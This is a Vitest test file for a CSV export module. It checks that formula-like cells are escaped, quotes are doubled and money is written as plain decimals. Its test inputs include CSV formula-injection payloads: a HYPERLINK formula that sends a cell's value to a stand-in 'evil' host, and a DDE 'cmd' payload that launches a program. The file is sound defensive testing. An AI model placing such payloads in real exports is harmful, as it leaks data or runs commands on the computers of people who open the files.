import { describe, it, expect } from "vitest";
import { csvCell, csvRow, csvMoney } from "@/core/csv";

describe("CSV cells (24 A-7)", () => {
  it("a cell a spreadsheet would run as a formula opens as text; quotes are doubled; plain numbers stay numbers", () => {
    expect(csvCell('=HYPERLINK("https://evil/?"&A1,"open")')).toBe(`"'=HYPERLINK(""https://evil/?""&A1,""open"")"`);
    for (const lead of ["=", "+", "-", "@", "\t", "\r"]) expect(csvCell(`${lead}cmd|' /C calc'!A0`).startsWith(`"'${lead}`)).toBe(true);
    expect(csvCell("-2+3")).toBe(`"'-2+3"`);
    expect(csvCell("-7200.00")).toBe('"-7200.00"');
    expect(csvCell(12)).toBe('"12"');
    expect(csvCell("Audit the vault")).toBe('"Audit the vault"');
    expect(csvCell(null)).toBe('""'); expect(csvCell(undefined)).toBe('""');
    expect(csvRow(["a", "@b", 3])).toBe(`"a","'@b","3"`);
  });

  it("writes money as a plain decimal, the same in every export (24 T-9)", () => {
    expect(csvMoney(480000n)).toBe("4800.00"); expect(csvMoney("135050")).toBe("1350.50"); expect(csvMoney(5)).toBe("0.05"); expect(csvMoney(-720000n)).toBe("-7200.00");
    expect(csvCell(csvMoney(-720000n))).toBe('"-7200.00"'); // a number, never opened as a formula
  });
});
